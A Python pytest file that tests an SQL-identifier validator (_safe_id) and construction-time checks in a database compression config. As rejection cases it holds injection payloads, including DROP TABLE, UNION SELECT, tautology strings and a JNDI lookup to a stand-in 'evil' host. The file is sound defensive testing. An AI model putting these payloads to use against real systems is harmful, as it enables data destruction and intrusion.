"""
Cycle 67 -- SQL injection prevention in compression.py

Tests that:
1. _safe_id rejects malicious SQL identifiers
2. _safe_id accepts valid identifiers  
3. CompressionConfig.__post_init__ validates at construction time
4. _build_compression_settings validates orderby columns
"""
import pytest

from shared.database.compression import (
    _safe_id,
    _SAFE_IDENTIFIER_RE,
    CompressionConfig,
    CompressionInterval,
    SegmentBy,
)


# -- _safe_id unit tests ------------------------------------------

class TestSafeId:
    """_safe_id must accept valid SQL identifiers and reject malicious ones."""

    @pytest.mark.parametrize("name", [
        "prices",
        "ohlcv_1m",
        "_private_table",
        "Symbol",
        "a",
        "table_123",
        "____underscores",
    ])
    def test_valid_identifiers_pass(self, name: str):
        assert _safe_id(name) == name

    @pytest.mark.parametrize("name,reason", [
        ("prices; DROP TABLE users--", "SQL injection with semicolon"),
        ("' OR '1'='1", "Classic SQL injection"),
        ("table name", "Space in identifier"),
        ("table-name", "Hyphen in identifier"),
        ("123abc", "Starts with digit"),
        ("", "Empty string"),
        ("table.name", "Dot in identifier"),
        ("a' UNION SELECT *--", "UNION injection"),
        ("${jndi:ldap://evil}", "JNDI injection attempt"),
    ])
    def test_malicious_identifiers_rejected(self, name: str, reason: str):
        with pytest.raises(ValueError, match="Invalid SQL identifier"):
            _safe_id(name)


# -- CompressionConfig construction-time validation ----------------

class TestCompressionConfigValidation:
    """CompressionConfig must reject bad identifiers at construction."""

    def test_valid_config_succeeds(self):
        config = CompressionConfig(
            hypertable_name="ohlcv_1m",
            compress_after=CompressionInterval.ONE_DAY,
            segment_by=SegmentBy.SYMBOL,
            orderby_columns=["time"],
        )
        assert config.hypertable_name == "ohlcv_1m"

    def test_malicious_hypertable_name_rejected(self):
        with pytest.raises(ValueError, match="Invalid SQL identifier"):
            CompressionConfig(
                hypertable_name="ohlcv_1m; DROP TABLE users--",
                compress_after=CompressionInterval.ONE_DAY,
            )

    def test_malicious_orderby_column_rejected(self):
        with pytest.raises(ValueError, match="Invalid SQL identifier"):
            CompressionConfig(
                hypertable_name="ohlcv_1m",
                orderby_columns=["time", "col; DROP TABLE x--"],
            )

    def test_empty_hypertable_name_rejected(self):
        with pytest.raises(ValueError, match="Invalid SQL identifier"):
            CompressionConfig(hypertable_name="")

    def test_multiple_valid_orderby_columns(self):
        config = CompressionConfig(
            hypertable_name="ohlcv_1m",
            orderby_columns=["time", "symbol", "exchange_id"],
        )
        assert config.orderby_columns == ["time", "symbol", "exchange_id"]


# -- Predefined configs validation ---------------------------------

class TestPredefinedConfigs:
    """All predefined DEFAULT_COMPRESSION_CONFIGS must pass validation."""

    def test_predefined_configs_import(self):
        from shared.database.compression import PREDEFINED_CONFIGS
        assert len(PREDEFINED_CONFIGS) > 0

    def test_predefined_configs_are_valid(self):
        from shared.database.compression import PREDEFINED_CONFIGS
        for config in PREDEFINED_CONFIGS.values():
            # Should not raise
            _safe_id(config.hypertable_name)
            for col in config.orderby_columns:
                _safe_id(col)
